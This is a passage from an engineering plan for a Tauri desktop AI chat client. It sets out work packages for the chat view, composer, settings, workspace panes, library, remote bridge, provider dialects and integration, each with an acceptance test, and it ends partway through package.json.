- **Registrations**: P09 commands (§4.6.2 list incl. `app.agents`, `app.newIncognito`, `app.library`, `approval.allowAll`, `approval.review`, `workspace.locate`, `chat.tags`, `chat.editInstructions`); the command-context provider (focus from `data-rc-focus="composer|messages|attention"` + composer `data-empty`); the pane opener (`setInspector`); the keymap `onEscape` implementing §2.12 steps 2–5 (page back, find bar via `data-rc-find` close callback, blur composer with text, double-Esc stop with the "Press Esc again to stop" hint).
- New-conversation flows per §1.2 (Ctrl+N with `reuseEmpty`, Ctrl+Shift+N, Ctrl+O via `@tauri-apps/plugin-dialog` `open({directory:true})` + `touchWorkspace`; view switching via `setView`). Chat menu actions call P01 actions and `engine()`. Export uses P01 `exportConversation`.

**Acceptance**: tsc clean; vitest for pure helpers (breadcrumb model, attention-item ordering incl. new rows, approval shortcut focus rule, palette result ranking/merging and prefix parsing (`m:`, `@`, `tag:`), Ctrl+N target resolution, sidebar stable-order rule (no reorder while hovered; reorder on focus), shared-folder detection, Agents sheet grouping, inspector tab overflow + stable Alt+n mapping). Manual after P99: all §2.1–§2.5 behaviours in both modes; view switch opens that mode's last conversation; keyboard-only navigation of sidebar and palette; Esc rule (blur, double-Esc stop); needs-you pill visible from Settings; window drag/maximize/snap via Win+arrows; 960 px window shows rail behaviour correctly; a crash thrown inside a pane shows the pane fallback only.

### P10 — Chat view, Markdown, artifacts (wave 2)

**Owns**: `src/chat/**`.
**Reads**: §2.4, §2.9, §2.15, §2.15b, §3.6, §3.8 (P07 desktop commands `artifact_put`, `desktop_write_temp`; P05 `git_status`, `paths_exist`) and §4.8 (`core/rust.ts` wrappers), performance.md §3–§6, legacy `MessageView.tsx`, `ToolCard.tsx`, `Markdown.tsx`, `hljs.css`, `utils.ts normalizeMath`.

**Brief**: `ChatView` for `uiStore.activeId`: empty state when `useIsEmpty(activeId)`; skeleton while `useMessagesStatus` is `"loading"` (after 300 ms), InlineError on `"error"`; otherwise `usePath` → turn grouping model (pure `groupTurns(path)`), `VirtualList` with stick-to-bottom, jump pill, highlight flash, paging not needed (full load). Each message row is wrapped in an `ErrorBoundary`. Components:
- `UserMessage` with hover actions Copy · Edit · ⋯ (Branch, Rewind to here ▸, Delete) and the **inline editor** (Save & resend → `engine().editMessage(…, true)`, Cancel; Developer mode: Save without resending).
- `AssistantMessage` (footer, Copy · Regenerate · ⋯ with Edit text (Developer mode), Branch, Rewind ▸, Raw (`getDebug` → json overlay; summary note when `full:false`), Logprobs, Read aloud (S), Delete with undo toast; version pager via `siblingsOf`/`selectSibling`); **pending state** "Waiting for {provider}… Ns" + `LiveMessage.status` until the first delta.
- `TurnGroup` ("Worked for … · N steps · $cost", read-only folding) and the **post-turn changes footer** ("N files changed +a −b · Review → `runCommand("changes.reviewTurn", turnId)` · Undo turn → `engine().undoTurn` with `confirm()`").
- `ToolRow` (unified for agent, MCP, computer and custom tools; states; detail: diff via P02 `DiffView` from `toolMeta.hunks`, output with "Show all", screenshots via `useBlobUrl`, args JSON; Undo → `engine().undoChange`; Stop → `engine().killTool`; Respond (custom tools) → `runCommand("composer.replyTool", callId)`).
- `NoticeRow`, `ErrorRow` (the §2.4 table by `errorCode`, incl. rate-limit countdown from the live status, 402 "Add credits ↗", local server not running, `stream_dropped`/`interrupted` with Continue (`engine().continue`) / Retry), reasoning disclosure, streaming message via `useLiveMessage`.
- Empty states (§2.15): chat greeting with starters, favorites row, `<Slot id="assistant-picker">` and the **Instructions** chip (→ `runCommand("chat.editInstructions")`); workspace folder card via `gitStatus` / `projectInstructions` / `pathsExist` (folder-missing variant → `runCommand("workspace.locate", path)`); Workspace view with no folders.
- **Find in chat** (`chat.find`, Ctrl+F): find bar over the loaded path (pure `findInPath(path, query)` → hits with message index and offsets), match count, Enter/Shift+Enter/F3, `scrollToIndex` + `<mark>` highlighting in rendered blocks; registers its close callback for the Esc rule (`data-rc-find`).
**Markdown** (`src/chat/markdown/`): block splitter, `MdBlock` memo + LRU cache, live tail rules, lowlight with on-demand grammars (`import.meta.glob`), **idle auto-detect for unlabelled fences** (§3.6, cached by hash), lazy KaTeX + CSS, **Mermaid** lazy render after the block closes with `securityLevel:"strict"` (source toggle, copy SVG, save PNG, open as artifact; if it can't run under the app CSP, render inside the `rcart` sandbox), **click-to-load https images** via P03 `fetchBinary` → blob URL, code block actions (§1.3 C7: copy, save as (`@tauri-apps/plugin-dialog` `save()`, then `call("write_file", {root: <folder of the chosen path>, path: <file name>, content})`), apply to workspace file (diff preview dialog with P02 `DiffView` + `core/diff.ts`, then `call("write_file")` with the workspace root), insert into composer (`runCommand("composer.insert", code)`), run in terminal (`runCommand("terminal.run", code)`, shell fences only), open as artifact, wrap toggle, collapse > 40 lines, language label + `title=` filename), port `hljs.css` to `src/chat/markdown/hljs.css` using tokens for both themes. P10's Markdown is internal (other packages use P02 `SimpleMarkdown`).
**Artifacts** (`src/chat/artifacts/`): detection from fences on message completion (`artifactStore` via `upsertArtifact`, ids stable per message+block), artifact card (also registered as slot `artifact-card`), Artifacts pane (`registerPane` with `wide: true`, empty state), preview via `artifactPut` + sandboxed iframe, versions, Save/Copy/Open in browser (`writeTemp` + opener), Fullscreen via `setInspector(mode, {fullscreen})`. React artifacts (S): sucrase lazy + React/ReactDOM UMD inlined from lazy `?raw` imports (`react/umd/react.production.min.js?raw`, `react-dom/umd/react-dom.production.min.js?raw`, React 18) so they work in production builds. Generated images (C14 image mode): inline with lightbox and Save.
Register P10 commands (§4.6.2 incl. `chat.find`, `pane.artifacts`). Dev perf HUD (`localStorage.rcPerf="1"`) and `/perf-seed <n>` dev command calling P01 `seedPerfFixtures`.

**Acceptance**: tsc clean; vitest for `groupTurns` (incl. turn cost and changed-files summary), block splitter (fences, `$$`, lists, tables, unclosed fence), artifact detection, read-only fold logic, `findInPath`, ErrorRow mapping by code, autodetect cache. Perf (after P99, fixtures): 1,000-message chat first paint ≤ 150 ms, scroll 60 fps with ≤ 3,000 list DOM nodes, streaming ≤ 6 ms/frame, no long tasks > 50 ms; only the newest message animates; switching to a non-empty chat never flashes the empty state.

### P11 — Composer and model picker (wave 2)

**Owns**: `src/composer/**`.
**Reads**: §2.6, §2.10, legacy `Composer.tsx`, `QuickControls.tsx`, `ModelPicker.tsx`.

**Brief**: `ComposerArea` (§2.6) for the active conversation: tokens row (attachments with thumbnails via `useBlobUrl` for ingested refs or object URLs for pending files; active tools tokens removable; "Planning" badge in plan mode), textarea with `field-sizing: content` (no JS auto-grow) carrying `data-rc-focus="composer"` and `data-empty`, send/stop (+ "Esc twice to stop" hint, Queue ↵ when running with text), centered variant when `useIsEmpty(convId)`, waiting-for-approval state, no-key card only when `providers.providerHasKey(id) === false` (never while `null`), folder-missing card (sending disabled), drafts (`saveDraft`/`loadDraft`), ↑ in an empty composer loads the last user message into the composer in "editing" mode (banner "Editing message · Esc to cancel"); sending calls `engine().editMessage(convId, msgId, text, true)` (creates a sibling version). **+ menu** (P02 Menu): files (`@tauri-apps/plugin-dialog` or `<input type=file>`), folder context (Chat), Web toggle (`updateConversation` tools.web, shown when `caps.webSearch`), Connectors submenu (servers from `settings.mcpServers` + `mcpStore` status; writes `tools.connectors`), Use my computer (first time opens `computer-explainer` overlay), Prompt library submenu (`<Slot id="prompt-picker">` + "Browse library…" → `openLibrary("prompts")`), Assistant submenu (`<Slot id="assistant-picker" compact>`), Image mode (S, C14: image-output models only; sets `modalities` and shows aspect/size chips). **Permission chip** (§2.6: Plan, divider, permission levels; colours; **Shift+Tab cycle only when focused and empty, Plan → Read only → Ask → Auto-edit, never Full access**; choosing Full access from the menu shows the first-time `confirm()` per workspace (per chat in Chat mode) and stores `WorkspaceInfo.fullAccessConfirmed` via `updateSettings` when "Don't ask again" is ticked) writing `agentMode`. **Model chip** popover (search, favorites, recent, suggested, per-row badges, "no tools"/"no vision" tags; Ctrl+M; chip warning badge and composer hint per §1.2 *Model fit*) and `ModelPickerHost` full picker (§2.10; facets, virtualized table, family rows with via chips → `settings.familyRoutes`, details pane incl. OpenRouter endpoints via `providers.loadEndpoints`, set default, favorites) — it serves `uiStore.overlay` kind `model-picker`: with `convId` + purpose `conversation` it updates that conversation; otherwise it calls `onPick(ref | null)` (this backs P01's `pickModel`). Before the catalog is ready the chip shows the stored ref's short name without caps badges. **Think chip** from `caps.reasoning` writing `params` (`reasoning.effort` / `reasoning.enabled` / `reasoning.max_tokens`). **@mentions** (debounced 60 ms `list_files_json`; project knowledge names in Chat), **slash menu** (`useCommands` with `slash`, filtered by mode; plus templates **without** a shortcut — templates with a shortcut already appear as slash commands), **prompt fill** inline fields using `parseTemplate`/`fillTemplate` (`{{clipboard}}` via `navigator.clipboard.readText`, `{{date}}`, `{{selection}}` = `window.getSelection()` captured at open), drop overlay + paste images, Developer `⋯`.
**Sending**: `engine().runSlash(convId, text)` first for `/…` text without attachments, else `engine().send(convId, {text, attachments}, {whenBusy})` where `whenBusy` is `"queue"` for Enter while running or waiting and `"interrupt"` for Ctrl+Enter while running (Ctrl+Enter with an approval pending and an **empty** composer is `approval.allow`, §2.5); queued items show in the attention bar; `no_key` → card; `unavailable` (folder missing) → card. Register commands (§4.6.2 P11 list, incl. hidden `composer.insert` and `composer.replyTool` with arg = callId) and slot `model-chip` (supports `purpose`, `value`/`onChange`, `allowNone`, "Browse all…" → `pickModel`). Voice dictation (S): MediaRecorder → P03 `fetchBinary` multipart upload to a transcription-capable provider.

**Acceptance**: tsc clean; vitest for the @mention trigger/replace logic, slash parsing/filtering (no duplicate templates), prompt fill state machine, Shift+Tab cycle order (Full access excluded; no cycle when text present), `whenBusy` choice by key and state, model-fit warnings (tools/vision, unknown caps → none), model popover ranking (favorites → recent → fuzzy). Perf: typing latency p95 ≤ 16 ms idle / ≤ 24 ms while streaming (measured with the HUD's event timing).

### P12 — Settings pages, onboarding, usage (wave 2)

**Owns**: `src/settings/**`, `src/onboarding/**`.
**Reads**: §2.12 (quick-ask binding), §2.13, §2.14, §2.15b, §3.3 (usage rows, export formats), §3.5.6, §3.8 (P07 `app_info`, `desktop_check_update`, `open_data_dir`) and §4.8 (`core/rust.ts`), providers.md §9.1, legacy `SettingsDialog.tsx`, `McpSettings.tsx`.

**Brief**: `SettingsPage` (§2.13): nav from `useSettingsSections()`, search over all `entries` plus `getSettingsSearchEntries()` (Library results from P14) (fuzzy) with grouped results and scroll-to/flash via anchors, Back (Esc handled by P09's onEscape through `closePage()`), each section in an `ErrorBoundary`. Register and implement the core sections: general (utility model via `<Slot id="model-chip" purpose="utility" allowNone>`; quick-ask `KeyRecorder` reading/writing `settings.desktop.quickAskHotkey` and showing `uiStore.desktop.quickAskError` inline), appearance (live `applyAppearance` preview via settings; "Open Artifacts automatically"), providers (cards: status dot, write-only key field with Test/Remove/Get a key, balance via `providers.account` (failures just omit the balance), model count, Refresh, **"Not protected"** badge when `providers.keyBackend(id) === "file"`, **"Unencrypted"** badge for non-loopback `http:` base URLs, Advanced sheet: base URL (change → `providers.rebindKey(id, origin)`; a `cancelled` result keeps the old URL), dialect select, headers JSON, manual models; "+ Add provider" templates from `providers.listProviderDefs()`; detected local servers), models (defaults via `<Slot id="model-chip" purpose="default-chat">` / `"default-workspace"`, favorites reorder (drag or ↑↓ buttons), hidden models, preferDirect, enrichFromOpenRouter), chat-defaults (default instructions, default Web search → `defaultTools.web`, `<Slot id="tune-editor" mode="defaults">`, default assistant select from `libraryStore`), agent, connectors (port of McpSettings with approval policy select and the §3.4 help text, Paste JSON, sheet editor, tools list, logs via `engine().mcp.logs`, Retry via `engine().mcp.reconnect`, example cards), computer, keyboard (all commands, `effectiveKeys` (multiple keys), `KeyRecorder`, conflicts, reset; `external` commands (quick ask) edit their own setting and are excluded from conflicts), usage (charts as inline SVG bars from `queryUsage`, breakdowns, most expensive chats from `convStore`, CSV export, budget controls, balances, empty state "Tracking started on {date}"), data (storage usage + persistence state with "Request protection", Export all (v2 backup) and Export compatible, Import, clear debug, Rebuild search index (`rebuildSearchIndex`), delete all with type-to-confirm, open data folder `openDataDir()`, backups folder), about (`appInfo()`, `checkUpdate()` / install via `runCommand("app.installUpdate")` (P07 flushes first), channel, run setup again). Each section supplies `entries` for search. The `assistants`, `prompts` and `memory` sections no longer exist (Library page, P14). **Onboarding** (§2.14) 4 steps with key validation through `providers.setKey`, "Not protected" note for the file backend, offline/unreachable fallback ("Can't reach OpenRouter · Retry · Continue with local models / Skip for now"), local detection from `catalogStore.status`, curated models via `curatedModels()` with skeleton cards and InlineError, "Browse all…" → `pickModel("onboarding")`, folder choice via plugin-dialog, the quick-ask switch (sets `quickAskHotkey` to `"Ctrl+Alt+Space"` and shows `quickAskError`), sets `onboardingDone`. Register `settings.open.<section>` commands and `app.onboarding`.

**Acceptance**: tsc clean; vitest for settings search ranking (incl. external entries), CSV export formatting, usage aggregation by day/model/provider/project, key field state machine (empty → validating → valid/invalid), "Unencrypted" origin rule (loopback forms), onboarding step-2 offline branch. Manual: every setting persists across restart; settings search finds "temperature" (in chat-defaults), "hotkey", "MCP", and a prompt by name (opens Library); onboarding completes on a fresh profile with OpenRouter, with only Ollama, and offline with Ollama.

### P13 — Workspace panes: Files, Changes, Plan, Terminal (wave 2)

**Owns**: `src/workspace/**`.
**Reads**: §2.7, §3.8 (workspace commands), §4.8 (types and `core/rust.ts` wrappers), legacy `FileTree.tsx`, `ToolCard.tsx` (TodoList), `WorkspaceMenu.tsx`.

**Brief**: `registerWorkspacePanes()` registers panes `files`, `changes`, `plan`, `terminal` with badges (there is no `context` pane; the Context breakdown lives in P15's Info pane), the slots `file-preview` and `workspace-settings`, and commands (§4.6.2 P13 list incl. `files.preview` (arg = path) and `changes.reviewTurn` (arg = turnId)). Rust shapes and calls come from P01's `src/core/rust.ts` (no local mirrors). **Files**: lazy tree via `list_dir_entries` flattened into a fixed-row `VirtualList`, git letters from `gitStatus`, filter box (`list_files_json`, "Indexing N files…" on first build), preview split using `filePreview` (text with line numbers, images, documents with PDF page selector), actions (mention → `runCommand("composer.insert", "@path ")`, open externally via opener, reveal, copy path); refresh on `files:changed` events for this workspace and on window focus; folder-missing state. **Changes**: session section from the active conversation's tool messages (`FILE_CHANGE_TOOLS`, `toolMeta.hunks`, undo per file → `engine().undoChange`, Undo all → `engine().undoTurn` per turn in reverse with `confirm()`), git section (`gitStatus`, `gitDiff` → `parseUnifiedDiff`, stage/unstage/discard with confirm, discard result toast "Moved 2 untracked files to backup · Undo" → `gitRestoreDiscarded(root, backupDir)`, commit with message, ✨ Generate → `providers.runUtility(utilityModel ?? conv.model, system, [{role:"user", content: diff}], …)` over the staged diff (≤ 30k chars)), timeline of turns with Rewind ▸ (`engine().rewind`); `changes.reviewTurn` scrolls to and expands that turn. Diffs use P02 `DiffView` (unified/split, 600 lines then "Show all"). **Plan**: todos list; plan proposal rendered with P02 `SimpleMarkdown`, Approve & run ▾ (`engine().approvePlan`), Revise (`engine().revisePlan`), per-line comments. **Terminal**: `@xterm/xterm` + `@xterm/addon-fit` (lazy-loaded chunk), tabs, `ptyOpen/ptyWrite/ptyResize/ptyKill`, theme from CSS variables, agent background commands (from tool messages with `toolMeta.background` and `list_processes`) as read-only tabs polling `command_output(id, true)` every 500 ms while running (polling is fine here: it's not a streaming path and stops when the pane is hidden), Stop → `kill_command`; command `terminal.run` opens a new PTY tab and writes the command (with a `confirm()` when not in Full access); Ctrl+` / Alt+4 toggles. **Workspace settings sheet** (slot): name, instructions, default model (`<Slot id="model-chip" purpose="workspace" allowNone>`), default permission, connectors; writes `settings.workspaces`. Each pane renders its own empty state (§2.7).

**Acceptance**: tsc clean; vitest for tree flattening, session-changes aggregation (+/−, undone handling), unified-diff parsing round trip with `git_diff` fixture text (`?raw`), terminal tab state reducer, discard → restore flow with a fake `call`. Manual: browse a 50k-file repo smoothly; stage/commit in a temp repo; discard an untracked file and restore it from the toast; run `npm test` in the terminal; agent background dev server visible as a tab and stoppable; palette `@file` opens the preview.

### P14 — Library: projects, assistants, prompts, memory, knowledge (wave 2)

**Owns**: `src/library/**`.
**Reads**: §1.3 O1–O3, O5, O7, §2.13b (Library page), §4.2 library and UI actions, §4.6.2 (`findSlash`), §4.6.4 (search entries), §4.6.5 slots.

**Brief**: `LibraryPage` (§2.13b; `uiStore.page` kind `library`; nav Assistants · Prompts · Projects · Memory (S); search, tag filter, cards/rows, empty states; each tab in an `ErrorBoundary`) and `registerLibrary()`, which registers slots `assistant-picker`, `prompt-picker`, `project-editor`, settings search entries (`registerSettingsSearchEntries`: "Library ▸ Assistants/Prompts/Projects/Memory" plus each assistant and prompt by name, opening `openLibrary(tab, id)`), and commands (`library.open.<tab>`, `prompt.insert.<id>` per template — re-registered when prompts change — `prompt.new`, `assistant.new`, `project.new`, `chat.newWithAssistant`, and slash commands for templates with `shortcut`; a shortcut whose name `findSlash` already maps to another command is skipped at registration and rejected in the editor with "/review is already a command"). There are no Settings sections for assistants/prompts/memory any more. **Assistants**: list with built-ins (from `BUILTIN_ASSISTANTS`, "Duplicate to edit"), editor sheet (name, emoji picker (small fixed set), description, model `<Slot id="model-chip" purpose="assistant" value onChange>` working on the **unsaved draft**, instructions, params via `<Slot id="tune-editor" mode="assistant">`, tools defaults (incl. web), permission default, starters), import/export JSON (keys never included), "New chat with…" → `newConversation({assistantId, model, systemPrompt: "", params, tools})` + `setActive`. **Assistant picker** slot: compact chip/menu used by the composer, the chat empty state and Tune; selecting sets `assistantId` (and model/params when the conversation is still empty, `messageCount === 0`). **Prompts**: list with tags/search, editor sheet (name, body with variable hints, tags, description, shortcut with the collision check), preview with `parseTemplate` and P02 `SimpleMarkdown`, prompt-picker slot (search + recent, calls `onPick`), Insert from the Library page → `closePage()` + `runCommand("composer.insert", <template body>)`; the composer handles fill. **Projects**: list + editor sheet (name, emoji, colour, instructions, default model (`<Slot id="model-chip" purpose="default-chat" value onChange allowNone>`, controlled), default assistant, knowledge files: add via dialog `open({multiple:true})` → text via `call("read_file", {root: dir, path: name, maxChars: 2_000_000})` (PDF/Office extraction included) or pasted text → chunk (~800 tokens, heading-aware) → `putKnowledgeChunks`; remove file; token totals with the whole-file vs retrieval indicator), "New chat in project". Move chats to a project is P09's menu writing `projectId`. **Memory** (S): global and per-project lists, add/edit/delete, enable switch, incognito explanation.

**Acceptance**: tsc clean; vitest for chunking (headings, size bounds), assistant import/export validation (rejects malformed, strips unknown fields), prompt tag filtering, shortcut collision rejection. Manual: create a project with a PDF and ask about it (knowledge injected; Info ▸ Context shows it); create an assistant from the Library and start a chat with it; `/` shows a template with a shortcut once and the fill form works; settings search for a prompt name opens it in the Library.

### P15 — Tune and Info panes (wave 2)

**Owns**: `src/tune/**`.
**Reads**: §2.7, §2.8, legacy `ParamsPanel.tsx`, `QuickControls.tsx`, `Combo.tsx`, P03 `params` exports.

**Brief**: `registerTune()` registers panes `tune` (Alt+5) and `info` (both modes, `orderByMode {chat: 15, workspace: 70}`, Alt+7), the slot `tune-editor`, and commands `pane.tune` (slash `/params`), `pane.info`, `tune.previewRequest` (→ `engine().previewRequest` → json overlay). `TuneEditor` (`mode: "conversation" | "defaults" | "assistant"`): header (assistant selector via `<Slot id="assistant-picker" compact>` in conversation mode; ⋯ Save as assistant (creates via `upsertAssistant`), Save as default for new chats (`updateSettings({defaultParams, defaultSystemPrompt})`), Reset all), "Sending to …" line + "Not sent" chips from `providers.buildChatRequest(...).dropped`, Instructions (conversation `systemPrompt`; the **inherited list shows every active source in send order** from `engine().contextBreakdown(convId).parts`, each collapsible and read-only with an Edit link resolved from `editTarget`: settings section → `openSettings`, workspace → `workspace-settings` slot, project → `project-editor` slot, assistant → `openLibrary("assistants", id)`, file (AGENTS.md) → opener, memory → `openLibrary("memory")`; `chat.editInstructions` focuses the box), Basics (`tier: "basic"` specs + Web search bound to `tools.web`), Providers section (OpenRouter only: endpoint table from `useEndpoints(ref)` with sort, pin first (`provider.order`), prefer, ignore (`provider.ignore`), fallbacks, data policy, ZDR, max price), Advanced (groups filtered by `scope` and support via `supportFor`, filter box, "N changed", reset per section and per param, JSON path on hover / Developer mode), Raw (extra body JSON with validation, Preview next request). Unset = Auto; set = accent rule + ↺. Controls from P02 (Slider, NumberField, Select, Combo, Switch, TextArea). Unknown-capability models show the §2.15 note. **Info pane** (§2.7, both modes): model card, stats, dates, project/assistant, and the **Context** section (S, W11) — bars per `ContextPart` (labelled by source), tools and messages tokens, % of `contextLength`, Compact now (`engine().compact`); refreshed on `message:done` and when opened; empty state "Stats appear after the first reply". Re-renders only on its own conversation's params and the catalog entry (narrow selectors). Both panes render inside P09's `ErrorBoundary`.

**Acceptance**: tsc clean; vitest for "changed" counting, reset semantics (enabled flags), section filtering by provider kind and support level, inherited-source list ordering and edit-target mapping (pure). Manual: every v0.3 parameter can be set and appears in the request preview; OpenRouter-only groups disappear for an Ollama model; endpoint pin/ignore writes `provider.order/ignore`; a workspace chat lists AGENTS.md and workspace instructions as inherited sources.

### P16 — Remote bridge and desktop remote UI (wave 2)

**Owns**: `src/remote/**`.
**Reads**: remote-control.md §5, §9, §10, §12.3; §4.9 deltas; §4.2 stores; §4.3 engine.

**Brief**: Implement the webview side of remote control against stores and `engine()` instead of `RemoteHost`: `src/remote/protocol.ts` (normative TS types incl. §4.9 deltas), `src/remote/diff.ts` (pure: `summarize`, `sanitizeMessage`, `publicSettings`, `diffState(prev, next, subs)` producing `conv.upsert/remove`, `run.state`, `approval.add/remove`, `msg.upsert/reset`, `conv.detail`, `todos`; pending content-only changes suppressed), `src/remote/bridge.ts` (`startRemoteBridge()`: `remote_bridge_ready`, listen `remote:request` and answer via `remote_reply` using handlers for every request kind (remote-control.md §5.4 + §4.9 additions: `chat.version`, `plan.decide`, `blob.get` reading P01 blobs), subscriptions from `remote:subscriptions`, store subscriptions → batched `remote_emit` (on store change, no timers), delta tap from `engine().on("delta")` with offsets (independent of rAF, so it streams while the window is hidden), Web Lock while enabled, auto-start `remote_start` when `settings.remote.enabled`, caps enforcement (allowAlways, allowEscalation, read-only) incl. the **post-defaults clamps** of §3.4/§4.9 in `chat.new`, first `chat.send` and `plan.decide`, slash text via `engine().runSlash(convId, text, "remote")` (acts on the phone's conversation), `pinMessages(convId, "remote", …)` for subscribed conversations, a `registerBeforeQuit` hook that stops the server cleanly, audit-worthy toasts (one action max), `via` stamping through `SendInput.via`), `RemotePanel` (settings section `remote` registered via `registerSettingsSection`, §10 of remote-control.md with exact warning copy; devices empty state), `PairDialog` registered as overlay `"remote-pair"` via `registerOverlay` (QR `<img src="data:image/svg+xml;utf8,…">`, address dropdown, code, countdown, confirmation view on `remote:pair-request`), the **reconnect dialog** on `remote:reconnect-request` (Allow / Revoke → `remote_confirm_reconnect`), `RemoteBadge` (registered as slot `remote-badge`), commands `remote.toggle`, `remote.pair`, `remote.settings` (`/remote`). Enabling remote forces close-to-tray (P07 reads settings and updates the tray label). There is no `PairDialogHost` export.

**Acceptance**: tsc clean; vitest for `diff.ts` per remote-control.md §12.3 (append → upsert, branch/clear → reset, pending content-only → none, completion → rev+1, sanitize strips debug/base64/secrets, `publicSettings` never includes keys/headers/mcp env — property test over random settings), request validators, and the clamp function (assistant with `agentMode:"full"` + `tools.computer` → Ask, computer off, for a device without `allowEscalation`; unchanged with it). Manual end-to-end with a phone after P99 (remote-control.md §12.4 checklist, plus: a phone on a new IP triggers the desktop reconnect dialog).

### P17 — Native dialects (wave 2)

**Owns**: `src/providers/dialects/anthropic.ts`, `src/providers/dialects/openai-responses.ts`, `src/providers/dialects/gemini.ts`, `src/providers/dialects/__tests__/**`, `src/providers/__fixtures__/anthropic/**`, `src/providers/__fixtures__/openai-responses/**`, `src/providers/__fixtures__/gemini/**`.
**Reads**: providers.md §5 (mapping tables, history conversion, stream normalisation, errors), §12; P03's `canonical.ts`, `reasoning.ts`, `toolschema.ts` exports.

**Brief**: Export `anthropicAdapter` (M), `responsesAdapter` (S), `geminiAdapter` (S), each a `DialectAdapter` (§4.4). Anthropic: Messages API with `max_tokens` required, adaptive thinking (`thinking:{type:"adaptive", display}` + `output_config.effort`) vs legacy `budget_tokens` (override table + retry-once-on-400 cache), signatures round-trip (thinking blocks first, unmodified), redacted thinking, tool_use/tool_result merging into one user message with images inside tool results, PDFs as `document` blocks, automatic prompt caching (≤ 4 breakpoints), server web search tool, `pause_turn` continuation, usage normalisation, `overloaded_error` retryable, stop reasons. Responses: event table providers.md §5.3, encrypted reasoning items (`include:["reasoning.encrypted_content"]`, `store:false`), function_call items, annotations, incomplete/failed. Gemini native (S): `streamGenerateContent?alt=sse`, thought parts, `thoughtSignature` on parts/tool calls, `functionCall`/`functionResponse`, inline images, grounding. Verify the open questions in providers.md (Anthropic structured-output field, Gemini thought-signature field, Grok `reasoning_effort` support) against current docs and record results in the hand-off. Map HTTP 402 / billing errors to `insufficient_credits`. Fixtures are loaded with `?raw` imports. P99 registers adapters with `providers.registerDialect`.

**Acceptance**: tsc clean; vitest golden tests per dialect from recorded fixtures (text, thinking + signature + tool_use, multiple tool calls, tool_result with image, error mid-stream, Responses encrypted reasoning carried to the next request, Gemini thought signature preserved) and history-conversion snapshots including a provider switch mid-conversation (foreign signatures dropped). Manual after P99 with real keys: multi-step agent run with thinking + screenshots on Anthropic direct; cache hits visible in stats.

### P99 — Integration, legacy removal, full acceptance (wave 3)

**Owns**: `src/main.tsx`, `src/App.tsx`, `src/bootstrap.ts`, `src/Recovery.tsx`, `src/app.css`, `index.html`, `src-tauri/src/lib.rs`, `src-tauri/src/main.rs`, `src-tauri/build.rs`, `src-tauri/tauri.conf.json`, `src-tauri/capabilities/**`, `src-tauri/permissions/**`, `docs/RELEASING.md`, and deletion of legacy files (`src/types.ts`, `src/store.ts`, `src/api.ts`, `src/agent.ts`, `src/mcp.ts`, `src/computer.ts`, `src/params.ts`, `src/utils.ts`, `src/styles.css`, `src/hljs.css`, `src/components/**`). May make minimal, listed edits elsewhere, and is the only package that may change dependencies after P00 (requests from hand-offs).

**Brief**: (0) First write `tauri.conf.json` (§6.4 incl. `devCsp`) and confirm `npm run tauri dev` starts and hot-reloads. (1) `lib.rs`: declare `pub mod net; pub mod workspace; pub mod remote; pub mod desktop;`; plugins in order: single-instance (callback → `desktop::on_second_instance`), opener, dialog, notification, window-state (deny label `quick`), global-shortcut, updater, process, autostart (S); `register_asynchronous_uri_scheme_protocol("rcart", desktop::artifact_protocol)`; `generate_handler!` with every command in §3.8; `setup` / `on_window_event` / `RunEvent::Exit` exactly as §3.7 (incl. `workspace::init`, `procs::shutdown`). (2) `build.rs`: `tauri_build::try_build(Attributes::new().app_manifest(AppManifest::new().commands(&[...every app command...])))`; `permissions/app-main.toml` defines the set `app-main` (all `allow-<command>` permissions); capabilities per §6.4 (main gets `app-main`; quick gets no app commands). (3) `index.html` with a 1 KB inline critical skeleton and `background:#161616` for dark. (4) `src/bootstrap.ts`: apply appearance from `loadSettings()` before render; `await bootstrapState(progress)` (progress view during migration; on `BootstrapError` render `Recovery.tsx`: Retry, Open data folder, Export raw backup (`exportRawBackup` + download), Start fresh (`resetDatabase({backup:true})`)); `providers.init({ getSettings: () => settingsStore.get(), updateSettings, subscribeSettings: (fn) => settingsStore.subscribe(fn), kvGet, kvSet, legacyApiKey, clearLegacyApiKey, setOnline })`; wire `online`/`offline` window events to `setOnline`; register dialects (`anthropic`, `openai-responses`, `gemini` from P17); `setEngine(createEngine({ providers }))`; `registerShell()`, `registerChat()`, `registerComposer()`, `registerSettings()`, `registerWorkspacePanes()`, `registerLibrary()`, `registerTune()`; `installKeymap(...)`; `startDesktopIntegration()`; `startRemoteBridge()`; **no `onCloseRequested` handler** (§3.12; P01 already flushes on `visibilitychange`/`pagehide`, P07 on quit); dev-only `?gallery=1`. (5) `App.tsx` (< 200 lines): `<AppLayout chatView={<ChatView/>} composer={<ComposerArea/>} settingsPage={<SettingsPage/>} libraryPage={<LibraryPage/>} onboarding={<Onboarding/>} overlays={<ModelPickerHost/>} />` (pages lazy) wrapped in a top-level `ErrorBoundary` with "Reload" and "Copy details" (region boundaries are each package's job). (6) Delete legacy files; remove now-unused npm deps (`rehype-highlight`, `idb-keyval` if unused). (7) Run the full acceptance (§7) and fix integration issues with minimal edits, listing each. (8) `docs/RELEASING.md`: updater key generation (`npm run tauri signer generate`), setting `plugins.updater.pubkey` and endpoints, enabling `createUpdaterArtifacts`, GitHub Release with `latest.json`.

**Acceptance**: `npm run build` and `npm run tauri build -- --debug` succeed; `npx tsc --noEmit -p tsconfig.json` and `-p tsconfig.test.json` zero errors; `npx vitest run` all green; `cargo test --manifest-path src-tauri/Cargo.toml --all-targets` green; `cargo check --manifest-path src-tauri/Cargo.toml --all-targets` clean; `npm run check:bundle` within budget; §7 checklists pass (incl. the security checks in §7.3); performance targets §3.11 measured with fixtures and recorded in the hand-off.

---

## 6. Manifests (verbatim)

### 6.1 `package.json` (P00)

```json
{
  "name": "routerchat",
  "private": true,
  "version": "1.0.0",
  "type": "module",
  "engines": { "node": ">=20" },
  "scripts": {
    "dev": "vite",
    "build": "tsc -p tsconfig.json && vite build",
    "preview": "vite preview",
    "tauri": "tauri",
    "typecheck": "tsc --noEmit -p tsconfig.json && tsc --noEmit -p tsconfig.test.json",
    "test": "vitest run",
    "test:watch": "vitest",
    "check:bundle": "node scripts/check-bundle.mjs",
    "remote:mock": "cargo run --manifest-path src-tauri/Cargo.toml --example remote_mock --"
  },
  "dependencies": {
    "@tauri-apps/api": "~2.12.0",
    "@tauri-apps/plugin-dialog": "~2.6.0",
    "@tauri-apps/plugin-opener": "^2.0.0",
    "@xterm/addon-fit": "^0.10.0",
    "@xterm/xterm": "^5.5.0",
    "highlight.js": "^11.10.0",
    "idb-keyval": "^6.2.1",
    "katex": "^0.16.11",
    "lowlight": "^3.3.0",
    "mermaid": "^11.4.0",
